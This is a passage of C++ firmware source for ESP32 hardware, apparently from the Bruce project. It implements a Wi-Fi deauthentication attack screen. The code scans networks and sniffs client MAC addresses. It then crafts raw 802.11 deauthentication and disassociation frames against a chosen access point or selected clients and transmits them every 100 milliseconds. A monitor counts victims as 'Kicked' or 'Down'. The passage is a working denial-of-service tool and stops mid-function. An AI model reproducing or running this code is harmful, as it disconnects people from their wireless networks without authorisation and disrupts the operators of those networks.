#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <TFT_eSPI.h>
#include <freertos/FreeRTOS.h>
#include "core/globals.h"

// ─────────────────────────────────────────────────────────────
// AttackMonitor — UniGeek logic (kick count + seconds down)
// ─────────────────────────────────────────────────────────────
class AttackMonitor {
public:
  enum Kind { KIND_DEAUTH, KIND_CSA, KIND_QUIET };
  enum St   { ST_UNKNOWN, ST_CONNECTED, ST_RECONNECTING, ST_KICKED, ST_DOWN };

  struct Client {
    uint8_t  mac[6];
    int8_t   rssi;
    uint32_t packets;
    uint32_t cDeauth, cReassoc, cAssocOk, cData;
    uint32_t tDeauth, tReassoc, tAssocOk, tData, tAny;
    uint32_t upIvl;
    uint8_t  stCur, stCand;
    uint32_t stCandSince;
  };

  static constexpr uint8_t MAX_CLIENTS = 24;

  void begin(Kind kind, const uint8_t ap[6],
             const uint8_t (*selected)[6], uint8_t selCount);
  void end();
  bool active() const { return _active; }
  void addSent(uint32_t n) { _sent += n; }
  void poll();
  void onScroll(int delta);
  void onPress();
  bool onBack();
  void draw(int x, int y, int w, int h);

private:
  bool _active = false;
  Kind _kind = KIND_DEAUTH;
  uint8_t _view = 0;
  uint8_t _lastPainted = 255;
  uint32_t _lastDraw = 0;
  bool _dirty = true;

  static AttackMonitor* _self;
  static uint8_t _apS[6];
  static portMUX_TYPE _mux;
  static Client _tbl[MAX_CLIENTS];
  static volatile uint8_t _count;

  uint8_t _selMacs[4][6] = {};
  uint8_t _selN = 0;

  Client _snap[MAX_CLIENTS];
  St _snapState[MAX_CLIENTS];
  uint8_t _order[MAX_CLIENTS] = {};
  uint8_t _snapCount = 0;
  int _scroll = 0;
  int _sel = 0;
  int _detailSel = 0;
  uint32_t _sent = 0;

  bool _isSelected(const uint8_t* mac) const;
  static int _find(const uint8_t* mac);
  static void _cb(void* buf, wifi_promiscuous_pkt_type_t type);
  St _state(const Client& c) const;
  void _commit(Client& c, uint32_t now);
  const char* _stateName(St s) const;
  uint16_t _stateColor(St s) const;
  uint8_t _metricCount(const Client* arr, int n) const;
  int _snapshotLive(Client* out) const;
  void _drawList(int x, int y, int w, int h);
  void _drawDetails(int x, int y, int w, int h);
  void _drawFooter(int x, int y, int w, int h, int clients, int metricN);
};

AttackMonitor*  AttackMonitor::_self = nullptr;
uint8_t         AttackMonitor::_apS[6] = {};
portMUX_TYPE    AttackMonitor::_mux = portMUX_INITIALIZER_UNLOCKED;
AttackMonitor::Client AttackMonitor::_tbl[AttackMonitor::MAX_CLIENTS] = {};
volatile uint8_t AttackMonitor::_count = 0;

static inline bool macEq(const uint8_t* a, const uint8_t* b) {
  return a && b && memcmp(a, b, 6) == 0;
}

void AttackMonitor::begin(Kind kind, const uint8_t ap[6],
                          const uint8_t (*selected)[6], uint8_t selCount) {
  _kind = kind;
  _view = 0;
  _lastPainted = 255;
  _scroll = _sel = _detailSel = 0;
  _sent = 0;
  _dirty = true;

  _selN = selCount > 4 ? 4 : selCount;
  for (uint8_t i = 0; i < _selN; ++i) memcpy(_selMacs[i], selected[i], 6);

  memcpy(_apS, ap, 6);
  portENTER_CRITICAL(&_mux);
  memset(_tbl, 0, sizeof(_tbl));
  _count = 0;
  for (uint8_t i = 0; i < _selN; ++i) {
    memcpy(_tbl[_count].mac, _selMacs[i], 6);
    _count++;
  }
  portEXIT_CRITICAL(&_mux);

  _self = this;
  esp_wifi_set_promiscuous_rx_cb(&AttackMonitor::_cb);
  esp_wifi_set_promiscuous(true);
  _active = true;
}

void AttackMonitor::end() {
  if (!_active) return;
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  esp_wifi_set_promiscuous(false);
  _self = nullptr;
  _active = false;
}

int AttackMonitor::_find(const uint8_t* mac) {
  for (uint8_t i = 0; i < _count; ++i)
    if (memcmp(_tbl[i].mac, mac, 6) == 0) return (int)i;
  return -1;
}

bool AttackMonitor::_isSelected(const uint8_t* mac) const {
  for (uint8_t i = 0; i < _selN; ++i)
    if (memcmp(_selMacs[i], mac, 6) == 0) return true;
  return false;
}

void AttackMonitor::_cb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!_self || !buf) return;
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;
  const auto* pkt = static_cast<const wifi_promiscuous_pkt_t*>(buf);
  const uint8_t* f = pkt->payload;
  const uint16_t len = pkt->rx_ctrl.sig_len;
  if (len < 16) return;

  const uint8_t ftype = (f[0] >> 2) & 0x03;
  const uint8_t sub   = (f[0] >> 4) & 0x0F;
  const uint8_t* a1 = f + 4;
  const uint8_t* a2 = f + 10;
  const uint8_t* a3 = (len >= 22) ? f + 16 : nullptr;

  if (!(macEq(a1, _apS) || macEq(a2, _apS) || (a3 && macEq(a3, _apS)))) return;
  const uint8_t* sta = macEq(a1, _apS) ? a2 : a1;
  if (!sta || (sta[0] & 0x01) || macEq(sta, _apS)) return;
  if (_self->_selN > 0 && !_self->_isSelected(sta)) return;

  const uint32_t now = millis();
  portENTER_CRITICAL(&_mux);
  int idx = _find(sta);
  if (idx < 0) {
    if (_count >= MAX_CLIENTS) { portEXIT_CRITICAL(&_mux); return; }
    idx = _count++;
    memset(&_tbl[idx], 0, sizeof(Client));
    memcpy(_tbl[idx].mac, sta, 6);
  }
  Client& c = _tbl[idx];
  c.rssi = pkt->rx_ctrl.rssi;
  c.packets++;
  c.tAny = now;
  if (ftype == 0) {
    if (sub == 12 || sub == 10) { c.cDeauth++; c.tDeauth = now; }
    else if (sub == 11 || sub == 0 || sub == 2) { c.cReassoc++; c.tReassoc = now; }
    else if (sub == 1 || sub == 3) {
      if (len >= 28) {
        const uint16_t st = (uint16_t)f[26] | ((uint16_t)f[27] << 8);
        if (st == 0) { c.cAssocOk++; c.tAssocOk = now; }
      }
    }
  } else if (ftype == 2) {
    if (macEq(a1, _apS)) {
      if (c.tData) {
        uint32_t ivl = now - c.tData;
        if (ivl > 15000) ivl = 15000;
        c.upIvl = c.upIvl ? (c.upIvl * 3 + ivl) / 4 : ivl;
      }
      c.cData++; c.tData = now;
    }
  }
  portEXIT_CRITICAL(&_mux);
}

AttackMonitor::St AttackMonitor::_state(const Client& c) const {
  const uint32_t now = millis();
  uint32_t upWin;
  if (c.upIvl == 0) upWin = 3000;
  else {
    upWin = c.upIvl * 3;
    if (upWin < 2000) upWin = 2000;
    if (upWin > 8000) upWin = 8000;
  }
  const bool up = c.tData && (now - c.tData) < upWin;
  const bool everOn = c.cData >= 2 || c.cAssocOk >= 1 || c.cReassoc >= 1;
  const bool reconnecting = c.tReassoc && (now - c.tReassoc) < 4000;
  if (reconnecting) return ST_RECONNECTING;
  if (up) return ST_CONNECTED;
  if (everOn) {
    uint32_t last = c.tData;
    if (c.tReassoc > last) last = c.tReassoc;
    if (c.tAssocOk > last) last = c.tAssocOk;
    return (now - last) < 10000 ? ST_KICKED : ST_DOWN;
  }
  return ST_UNKNOWN;
}

void AttackMonitor::_commit(Client& c, uint32_t now) {
  const St raw = _state(c);
  if (raw == (St)c.stCur) { c.stCandSince = 0; return; }
  if (c.stCandSince == 0 || raw != (St)c.stCand) {
    c.stCand = (uint8_t)raw;
    c.stCandSince = now ? now : 1;
    return;
  }
  uint32_t dwell = 500;
  if (raw == ST_CONNECTED) dwell = 2000;
  else if (raw == ST_DOWN) dwell = 1500;
  else if (raw == ST_KICKED) dwell = 800;
  else if (raw == ST_RECONNECTING) dwell = 0;
  if (now - c.stCandSince >= dwell) { c.stCur = (uint8_t)raw; c.stCandSince = 0; }
}

const char* AttackMonitor::_stateName(St s) const {
  switch (s) {
    case ST_CONNECTED: return "Connected";
    case ST_RECONNECTING: return "Reconnecting";
    case ST_KICKED: return "Kicked";
    case ST_DOWN: return "Down";
    default: return "-";
  }
}

uint16_t AttackMonitor::_stateColor(St s) const {
  switch (s) {
    case ST_KICKED:
    case ST_DOWN: return TFT_GREEN;
    case ST_RECONNECTING: return TFT_YELLOW;
    case ST_CONNECTED: return TFT_WHITE;
    default: return TFT_DARKGREY;
  }
}

uint8_t AttackMonitor::_metricCount(const Client* arr, int n) const {
  uint8_t m = 0;
  for (int i = 0; i < n; ++i) {
    const St s = (St)arr[i].stCur;
    if (s == ST_KICKED || s == ST_DOWN) ++m;
  }
  return m;
}

int AttackMonitor::_snapshotLive(Client* out) const {
  int n;
  portENTER_CRITICAL(&_mux);
  n = _count;
  memcpy(out, (const void*)_tbl, n * sizeof(Client));
  portEXIT_CRITICAL(&_mux);
  for (int i = 1; i < n; ++i) {
    Client cur = out[i];
    int j = i;
    while (j > 0 && out[j - 1].packets < cur.packets) { out[j] = out[j - 1]; --j; }
    out[j] = cur;
  }
  return n;
}

void AttackMonitor::poll() {
  if (!_active) return;
  const uint32_t now = millis();
  portENTER_CRITICAL(&_mux);
  for (uint8_t i = 0; i < _count; ++i) _commit(_tbl[i], now);
  portEXIT_CRITICAL(&_mux);
}

void AttackMonitor::onScroll(int delta) {
  _dirty = true;
  if (_view == 0) { _scroll += delta; if (_scroll < 0) _scroll = 0; }
  else if (_view == 1) {
    if (_snapCount == 0) return;
    _sel += delta;
    if (_sel < 0) _sel = _snapCount - 1;
    if (_sel >= _snapCount) _sel = 0;
  } else {
    _detailSel += delta;
    if (_detailSel < 0) _detailSel = 8;
    if (_detailSel > 8) _detailSel = 0;
  }
}

void AttackMonitor::onPress() {
  _dirty = true;
  if (_view == 0) {
    _snapCount = _snapshotLive(_snap);
    for (uint8_t i = 0; i < _snapCount; ++i) {
      _order[i] = i;
      _snapState[i] = (St)_snap[i].stCur;
    }
    _sel = _scroll < _snapCount ? _scroll : 0;
    _view = 1;
  } else if (_view == 1) {
    if (_snapCount == 0) return;
    _detailSel = 0;
    _view = 2;
  }
}

bool AttackMonitor::onBack() {
  _dirty = true;
  if (_view == 2) { _view = 1; _lastPainted = 255; return true; }
  if (_view == 1) { _view = 0; _lastPainted = 255; return true; }
  return false;
}

void AttackMonitor::draw(int x, int y, int w, int h) {
  if (!_active) return;
  const uint32_t now = millis();
  if (!_dirty) {
    if (_view == 1) return;
    if ((now - _lastDraw) < 400) return;
  }
  _lastDraw = now;
  _dirty = false;
  if (_view == 2) { _drawDetails(x, y, w, h); return; }
  _drawList(x, y, w, h);
}

void AttackMonitor::_drawList(int x, int y, int w, int h) {
  const uint8_t viewId = (_view == 1) ? 1 : 0;
  if (_lastPainted != viewId) { tft.fillRect(x, y, w, h, TFT_BLACK); _lastPainted = viewId; }

  const bool paused = (_view == 1);
  const int footerH = 28, rowH = 19, top = y + 2;
  const int visible = (h - 2 - footerH) / rowH;

  Client live[MAX_CLIENTS];
  int liveN = paused ? 0 : _snapshotLive(live);
  const int rows = paused ? _snapCount : liveN;

  if (visible > 0) {
    if (paused) {
      if (_sel < _scroll) _scroll = _sel;
      if (_sel >= _scroll + visible) _scroll = _sel - visible + 1;
    }
    const int maxScroll = rows > visible ? rows - visible : 0;
    if (_scroll > maxScroll) _scroll = maxScroll;
    if (_scroll < 0) _scroll = 0;
    const bool hasBar = rows > visible;
    const int rightEdge = x + w - (hasBar ? 7 : 3);

    tft.setTextSize(1);
    int drawn = 0;
    for (int i = 0; i < visible && i + _scroll < rows; ++i) {
      const int pos = i + _scroll;
      const int yy = top + i * rowH;
      const int ci = paused ? _order[pos] : pos;
      const Client& c = paused ? _snap[ci] : live[ci];
      const bool selected = paused && pos == _sel;
      const uint16_t bg = selected ? bruceConfig.priColor : TFT_BLACK;

      tft.fillRect(x, yy - 2, w - 3, rowH, TFT_BLACK);
      if (selected) tft.fillRoundRect(x, yy - 2, rightEdge - x, rowH, 3, bg);

      char mac[20];
      snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
               c.mac[0], c.mac[1], c.mac[2], c.mac[3], c.mac[4], c.mac[5]);
      tft.setTextDatum(TL_DATUM);
      tft.setTextColor(TFT_WHITE, bg);
      tft.drawString(mac, x + 3, yy);

      const St s = paused ? _snapState[ci] : (St)c.stCur;
      tft.setTextDatum(TR_DATUM);
      tft.setTextColor(selected ? TFT_WHITE : _stateColor(s), bg);
      tft.drawString(_stateName(s), rightEdge - 3, yy);
      tft.setTextDatum(TL_DATUM);
      ++drawn;
    }
    if (drawn < visible)
      tft.fillRect(x, top + drawn * rowH, w - 3, (visible - drawn) * rowH, TFT_BLACK);

    const int trackH = visible * rowH;
    tft.fillRect(x + w - 3, top, 3, trackH, 0x2104);
    if (rows > visible) {
      int sbH = max(4, trackH * visible / rows);
      if (sbH > trackH) sbH = trackH;
      int sbY = (trackH - sbH) * _scroll / max(1, rows - visible);
      tft.fillRect(x + w - 3, top + sbY, 3, sbH, bruceConfig.priColor);
    }

    if (rows == 0) {
      tft.setTextDatum(MC_DATUM);
      tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
      tft.drawString("Listening...", x + w / 2, top + trackH / 2);
      tft.setTextDatum(TL_DATUM);
    }
  }

  int metricN;
  if (paused) {
    int m = 0;
    for (int i = 0; i < _snapCount; ++i) {
      const St s = _snapState[i];
      if (s == ST_KICKED || s == ST_DOWN) ++m;
    }
    metricN = m;
  } else {
    metricN = _metricCount(live, rows);
  }
  _drawFooter(x, y, w, h, rows, metricN);
}

void AttackMonitor::_drawFooter(int x, int y, int w, int h, int clients, int metricN) {
  const bool paused = (_view == 1);
  const int footerH = 28;
  const int footerTop = y + h - footerH;

  tft.fillRect(x, footerTop, w, footerH, TFT_BLACK);
  tft.drawFastHLine(x, footerTop, w, TFT_DARKGREY);

  char data[40];
  snprintf(data, sizeof(data), "Clients: %u   Kicked: %u",
           (unsigned)clients, (unsigned)metricN);
  tft.setTextSize(1);
  tft.setTextDatum(MC_DATUM);
  tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  tft.drawString(data, x + w / 2, footerTop + 7);

  tft.drawFastHLine(x, footerTop + 14, w, TFT_DARKGREY);

  tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
  tft.setTextDatum(BC_DATUM);
  tft.drawString(paused ? "[Press] Details   [Back] Resume"
                        : "[Press] Pause Preview",
                 x + w / 2, y + h - 1);
  tft.setTextDatum(TL_DATUM);
}

void AttackMonitor::_drawDetails(int x, int y, int w, int h) {
  if (_lastPainted != 2) { tft.fillRect(x, y, w, h, TFT_BLACK); _lastPainted = 2; }
  if (_snapCount == 0) return;

  const Client& c = _snap[_order[_sel]];
  static const char* kLabels[9] = {
    "MAC", "State", "RSSI", "Kicks", "Reconn", "Assoc OK", "Data", "Last", "Silent"
  };
  String vals[9];
  char mac[18];
  snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
           c.mac[0], c.mac[1], c.mac[2], c.mac[3], c.mac[4], c.mac[5]);
  vals[0] = mac;
  vals[1] = _stateName((St)c.stCur);
  vals[2] = String((int)c.rssi) + " dBm";
  vals[3] = String(c.cDeauth);
  vals[4] = String(c.cReassoc);
  vals[5] = String(c.cAssocOk);
  vals[6] = String(c.cData);
  uint32_t last = c.tAny;
  if (c.tData > last) last = c.tData;
  if (c.tReassoc > last) last = c.tReassoc;
  if (c.tAssocOk > last) last = c.tAssocOk;
  uint32_t since = last ? (millis() - last) / 1000 : 0;
  vals[7] = c.tAny ? (String((millis() - c.tAny) / 1000) + "s ago") : "-";
  vals[8] = String(since) + "s";

  const int footerH = 14;
  const int rowH = 16;
  const int listH = h - footerH;
  const int visible = listH / rowH;

  tft.setTextSize(1);
  for (int i = 0; i < 9 && i < visible; ++i) {
    const int yy = y + 2 + i * rowH;
    const bool sel = (i == _detailSel);
    if (sel) tft.fillRoundRect(x, yy - 1, w, rowH - 1, 2, bruceConfig.priColor);
    tft.setTextDatum(TL_DATUM);
    tft.setTextColor(sel ? TFT_WHITE : TFT_DARKGREY, TFT_BLACK);
    tft.drawString(kLabels[i], x + 4, yy);
    tft.setTextDatum(TR_DATUM);
    tft.setTextColor(sel ? TFT_CYAN : TFT_WHITE, TFT_BLACK);
    tft.drawString(vals[i].c_str(), x + w - 4, yy);
  }

  tft.fillRect(x, y + h - footerH, w, footerH, TFT_BLACK);
  tft.drawFastHLine(x, y + h - footerH, w, TFT_DARKGREY);
  tft.setTextDatum(BC_DATUM);
  tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
  tft.drawString("[Back] Return", x + w / 2, y + h - 1);
  tft.setTextDatum(TL_DATUM);
}

// ─────────────────────────────────────────────────────────────
// DeauthMonitorScreen — menu + scan + start + run
// ─────────────────────────────────────────────────────────────
class DeauthMonitorScreen {
public:
  void onInit();
  void onUpdate();
  void onRender();
  void onBack();
  void onItemSelected(uint8_t index);
  void handleInput(int8_t dir); // 0 up, 1 down, 2 left, 3 right, 4 press, 5 back

private:
  struct MenuItem { const char* label; String value; };
  struct Target { String ssid = "-"; uint8_t bssid[6] = {0,0,0,0,0,0}; int channel = 1; };

  enum State { STATE_MAIN, STATE_SELECT_WIFI, STATE_SELECT_CLIENTS, STATE_DEAUTHING };

  State _state = STATE_MAIN;
  Target _target;
  int _mainSel = 0;
  int _scanSel = 0;
  int _clientSel = 0;
  int _mainScroll = 0, _scanScroll = 0, _clientScroll = 0;

  MenuItem _mainItems[4];
  int _mainCount = 0;
  MenuItem _scanItems[21];
  int _scanCount = 0;
  MenuItem _clientItems[22];
  int _clientCount = 0;

  char _scanLabels[20][52];
  char _scanValues[20][18];
  char _scanDisplay[20][24];
  uint8_t _scanChannels[20];
  int16_t _scanRssi[20];

  static constexpr int MAX_SELECTED_CLIENTS = 4;
  static constexpr int MAX_SEEN_CLIENTS = 20;
  struct ClientEntry { uint8_t mac[6]; int8_t rssi; char macStr[18]; };
  ClientEntry _seenClients[MAX_SEEN_CLIENTS] = {};
  uint8_t _seenClientCount = 0;
  uint8_t _clientOrder[MAX_SEEN_CLIENTS] = {};
  uint8_t _selectedClients[MAX_SELECTED_CLIENTS][6] = {};
  uint8_t _selectedClientCount = 0;

  AttackMonitor _monitor;
  uint32_t _lastInject = 0;
  uint16_t _seq = 0;

  void _showMain();
  void _selectWifi();
  void _showScanResults();
  void _scanClients();
  void _showClients();
  void _startDeauth();
  void _stopDeauth();
  void _injectDeauth();
  void _drawMenu(int x, int y, int w, int h, MenuItem* items, int count,
                 int selected, int& scrollOffset, const char* hint);
  bool _clientSelected(const uint8_t* mac) const;

  static DeauthMonitorScreen* _scanner;
  static portMUX_TYPE _lock;
  static void _clientCb(void* buf, wifi_promiscuous_pkt_type_t type);
};

DeauthMonitorScreen* DeauthMonitorScreen::_scanner = nullptr;
portMUX_TYPE DeauthMonitorScreen::_lock = portMUX_INITIALIZER_UNLOCKED;

void DeauthMonitorScreen::onInit() {
  tft.fillScreen(TFT_BLACK);
  _showMain();
}

void DeauthMonitorScreen::_showMain() {
  _state = STATE_MAIN;
  _mainSel = 0;
  _mainItems[0] = {"Access Point", _target.ssid};
  _mainItems[1] = {"Clients", _selectedClientCount ? String("Custom") : String("All")};
  _mainItems[2] = {"Start", ""};
  _mainCount = 3;
  onRender();
}

void DeauthMonitorScreen::onItemSelected(uint8_t index) {
  if (_state == STATE_MAIN) {
    if (index == 0) _selectWifi();
    else if (index == 1) _scanClients();
    else if (index == 2) _startDeauth();
  } else if (_state == STATE_SELECT_WIFI) {
    if (index == 0) { _selectWifi(); return; }
    int i = index - 1;
    if (i < 0 || i >= _scanCount) return;
    _target.ssid = _scanLabels[i];
    _target.channel = _scanChannels[i];
    sscanf(_scanValues[i], "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
           &_target.bssid[0], &_target.bssid[1], &_target.bssid[2],
           &_target.bssid[3], &_target.bssid[4], &_target.bssid[5]);
    _selectedClientCount = 0;
    _showMain();
  } else if (_state == STATE_SELECT_CLIENTS) {
    if (index == 0) { _scanClients(); return; }
    if (index == 1) { _selectedClientCount = 0; _showClients(); return; }
    int n = index - 2;
    if (n < 0 || n >= _seenClientCount) return;
    const uint8_t* mac = _seenClients[_clientOrder[n]].mac;
    int found = -1;
    for (uint8_t i = 0; i < _selectedClientCount; ++i)
      if (memcmp(_selectedClients[i], mac, 6) == 0) { found = i; break; }
    if (found >= 0) {
      for (uint8_t i = found; i + 1 < _selectedClientCount; ++i)
        memcpy(_selectedClients[i], _selectedClients[i + 1], 6);
      --_selectedClientCount;
    } else if (_selectedClientCount < MAX_SELECTED_CLIENTS) {
      memcpy(_selectedClients[_selectedClientCount++], mac, 6);
    }
    _showClients();
  }
}

void DeauthMonitorScreen::_selectWifi() {
  _state = STATE_SELECT_WIFI;
  onRender();
  WiFi.mode(WIFI_STA);
  WiFi.scanDelete();
  int total = WiFi.scanNetworks();
  _scanCount = total > 20 ? 20 : (total > 0 ? total : 0);
  for (int i = 0; i < _scanCount; ++i) {
    snprintf(_scanLabels[i], sizeof(_scanLabels[i]), "%s", WiFi.SSID(i).c_str());
    _scanChannels[i] = (uint8_t)WiFi.channel(i);
    snprintf(_scanValues[i], sizeof(_scanValues[i]), "%s", WiFi.BSSIDstr(i).c_str());
    snprintf(_scanDisplay[i], sizeof(_scanDisplay[i]), "%s CH%u",
             _scanValues[i], (unsigned)_scanChannels[i]);
    _scanRssi[i] = (int16_t)WiFi.RSSI(i);
  }
  WiFi.scanDelete();
  _showScanResults();
}

void DeauthMonitorScreen::_showScanResults() {
  _state = STATE_SELECT_WIFI;
  _scanSel = 0;
  _scanItems[0] = {"Rescan", ""};
  for (int i = 0; i < _scanCount; ++i)
    _scanItems[i + 1] = {_scanLabels[i], String(_scanDisplay[i])};
  onRender();
}

void DeauthMonitorScreen::_clientCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  auto* self = _scanner;
  if (!self || !buf || type != WIFI_PKT_DATA) return;
  const auto* pkt = static_cast<const wifi_promiscuous_pkt_t*>(buf);
  if (pkt->rx_ctrl.sig_len < 24) return;
  const uint8_t* f = pkt->payload;
  if ((f[0] & 0x0c) != 0x08) return;
  bool toDs = (f[1] & 1) != 0;
  bool fromDs = (f[1] & 2) != 0;
  if (toDs == fromDs) return;
  const uint8_t* ap = toDs ? f + 4 : f + 10;
  const uint8_t* sta = toDs ? f + 10 : f + 4;
  if (memcmp(ap, self->_target.bssid, 6) != 0 || (sta[0] & 1)) return;

  portENTER_CRITICAL(&self->_lock);
  for (uint8_t i = 0; i < self->_seenClientCount; ++i) {
    if (memcmp(self->_seenClients[i].mac, sta, 6) == 0) {
      self->_seenClients[i].rssi = pkt->rx_ctrl.rssi;
      portEXIT_CRITICAL(&self->_lock);
      return;
    }
  }
  if (self->_seenClientCount < MAX_SEEN_CLIENTS) {
    auto& e = self->_seenClients[self->_seenClientCount++];
    memcpy(e.mac, sta, 6);
    e.rssi = pkt->rx_ctrl.rssi;
    snprintf(e.macStr, sizeof(e.macStr), "%02X:%02X:%02X:%02X:%02X:%02X",
             sta[0], sta[1], sta[2], sta[3], sta[4], sta[5]);
  }
  portEXIT_CRITICAL(&self->_lock);
}

void DeauthMonitorScreen::_scanClients() {
  _state = STATE_SELECT_CLIENTS;
  onRender();
  _seenClientCount = _selectedClientCount;
  memset(_seenClients, 0, sizeof(_seenClients));
  for (uint8_t i = 0; i < _selectedClientCount; ++i) {
    memcpy(_seenClients[i].mac, _selectedClients[i], 6);
    snprintf(_seenClients[i].macStr, sizeof(_seenClients[i].macStr),
             "%02X:%02X:%02X:%02X:%02X:%02X",
             _selectedClients[i][0], _selectedClients[i][1], _selectedClients[i][2],
             _selectedClients[i][3], _selectedClients[i][4], _selectedClients[i][5]);
  }
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  esp_wifi_set_promiscuous(false);
  _scanner = this;
  esp_wifi_set_promiscuous_rx_cb(&_clientCb);
  esp_wifi_set_channel(_target.channel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);
  for (uint8_t pass = 0; pass < 2; ++pass)
    for (uint8_t i = 0; i < 13; ++i) delay(500);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  _scanner = nullptr;
  delay(10);
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
  _showClients();
}

bool DeauthMonitorScreen::_clientSelected(const uint8_t* mac) const {
  for (uint8_t i = 0; i < _selectedClientCount; ++i)
    if (memcmp(_selectedClients[i], mac, 6) == 0) return true;
  return false;
}

void DeauthMonitorScreen::_showClients() {
  _state = STATE_SELECT_CLIENTS;
  _clientItems[0] = {"Rescan", ""};
  static String allLabel;
  allLabel = String("[") + (_selectedClientCount ? " " : "x") + "] All";
  _clientItems[1] = {allLabel.c_str(), ""};

  for (uint8_t i = 0; i < _seenClientCount; ++i) _clientOrder[i] = i;
  for (uint8_t i = 1; i < _seenClientCount; ++i) {
    uint8_t key = _clientOrder[i], j = i;
    while (j > 0 && _seenClients[_clientOrder[j - 1]].rssi < _seenClients[key].rssi) {
      _clientOrder[j] = _clientOrder[j - 1]; --j;
    }
    _clientOrder[j] = key;
  }

  static char labels[MAX_SEEN_CLIENTS + 2][32];
  for (uint8_t i = 0; i < _seenClientCount; ++i) {
    auto& e = _seenClients[_clientOrder[i]];
    snprintf(labels[i + 2], sizeof(labels[i + 2]), "[%c] %s",
             _clientSelected(e.mac) ? 'x' : ' ', e.macStr);
    _clientItems[i + 2] = {labels[i + 2], ""};
  }
  _clientCount = _seenClientCount + 2;
  onRender();
}

void DeauthMonitorScreen::_startDeauth() {
  if (_target.ssid == "-") return;
  _state = STATE_DEAUTHING;
  _lastInject = 0;
  WiFi.mode(WIFI_MODE_APSTA);
  WiFi.softAP("Bruce", "12345678", _target.channel, true);
  _monitor.begin(AttackMonitor::KIND_DEAUTH, _target.bssid,
                 _selectedClients, _selectedClientCount);
  onRender();
}

void DeauthMonitorScreen::_stopDeauth() {
  _monitor.end();
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
  _showMain();
}

void DeauthMonitorScreen::_injectDeauth() {
  for (int r = 0; r < 3; ++r) {
    if (_selectedClientCount == 0) {
      uint8_t pkt[26] = {0xc0,0x00,0x3a,0x01, 0xff,0xff,0xff,0xff,0xff,0xff,
                         0,0,0,0,0,0, 0,0,0,0,0,0, 0xf0,0xff,0x02,0x00};
      memcpy(&pkt[10], _target.bssid, 6);
      memcpy(&pkt[16], _target.bssid, 6);
      memcpy(&pkt[22], &_seq, 2); _seq++;
      esp_wifi_set_channel(_target.channel, WIFI_SECOND_CHAN_NONE);
      esp_wifi_80211_tx(WIFI_IF_AP, pkt, sizeof(pkt), false);
      pkt[0] = 0xa0;
      esp_wifi_80211_tx(WIFI_IF_AP, pkt, sizeof(pkt), false);
    } else {
      for (uint8_t i = 0; i < _selectedClientCount; ++i) {
        uint8_t pkt[26] = {0xc0,0x00,0x3a,0x01, 0,0,0,0,0,0,
                           0,0,0,0,0,0, 0,0,0,0,0,0, 0xf0,0xff,0x02,0x00};
        memcpy(&pkt[4], _selectedClients[i], 6);
        memcpy(&pkt[10], _target.bssid, 6);
        memcpy(&pkt[16], _target.bssid, 6);
        memcpy(&pkt[22], &_seq, 2); _seq++;
        esp_wifi_set_channel(_target.channel, WIFI_SECOND_CHAN_NONE);
        esp_wifi_80211_tx(WIFI_IF_AP, pkt, sizeof(pkt), false);
        pkt[0] = 0xa0;
        esp_wifi_80211_tx(WIFI_IF_AP, pkt, sizeof(pkt), false);
      }
    }
    delay(1);
  }
}

void DeauthMonitorScreen::onUpdate() {
  if (_state != STATE_DEAUTHING) return;
  uint32_t now = millis();
  if (now - _lastInject >= 100) {
    _lastInject = now;
    _injectDeauth();
    _monitor.addSent(_selectedClientCount ? _selectedClientCount : 1);
    _monitor.poll();
    onRender();
  }
}

void DeauthMonitorScreen::onRender() {
  if (_state == STATE_DEAUTHING) {
    _monitor.draw(0, 20, tft.width(), tft.height() - 20);
    return;
  }
  if (_state == STATE_MAIN)
    _drawMenu(0, 20, tft.width(), tft.height() - 20,
              _mainItems, _mainCount, _mainSel, _mainScroll, "[Press] Select");
  else if (_state == STATE_SELECT_WIFI)
    _drawMenu(0, 20, tft.width(), tft.height() - 20,
              _scanItems, _scanCount + 1, _scanSel, _scanScroll, "[Press] Select");
  else if (_state == STATE_SELECT_CLIENTS)
    _drawMenu(0, 20, tft.width(), tft.height() - 20,
              _clientItems, _clientCount, _clientSel, _clientScroll, "[Press] Toggle");
}

void DeauthMonitorScreen::onBack() {
  if (_state == STATE_SELECT_WIFI || _state == STATE_SELECT_CLIENTS) _showMain();
  else if (_state == STATE_DEAUTHING) _stopDeauth();
  else if (_state == STATE_MAIN) { /* exit */ }
}

void DeauthMonitorScreen::handleInput(int8_t dir) {
  if (_state == STATE_DEAUTHING) {
    if (dir == 5) { if (!_monitor.onBack()) _stopDeauth(); onRender(); return; }
    if (dir == 4) { _monitor.onPress(); onRender(); return; }
    if (dir == 1 || dir == 3) { _monitor.onScroll(+1); onRender(); return; }
    if (dir == 0 || dir == 2) { _monitor.onScroll(-1); onRender(); return; }
    return;
  }
  int* selPtr = (_state == STATE_MAIN) ? &_mainSel :
                (_state == STATE_SELECT_WIFI) ? &_scanSel : &_clientSel;
  int count = (_state == STATE_MAIN) ? _mainCount :
              (_state == STATE_SELECT_WIFI) ? _scanCount + 1 : _clientCount;
  if (count <= 0) return;
  if (dir == 0) { *selPtr = (*selPtr == 0) ? count - 1 : *selPtr - 1; onRender(); }
  else if (dir == 1) { *selPtr = (*selPtr >= count - 1) ? 0 : *selPtr + 1; onRender(); }
  else if (dir == 4) { onItemSelected(*selPtr); }
  else if (dir == 5) { onBack(); }
}

void DeauthMonitorScreen::_drawMenu(int x, int y, int w, int h,
                                    MenuItem* items, int count,
                                    int selected, int& scrollOffset, const char* hint) {
  const int itemH = 22, footerH = 16;
  const int bodyH = h - footerH;
  const int visible = bodyH / itemH;
  if (selected < scrollOffset) scrollOffset = selected;
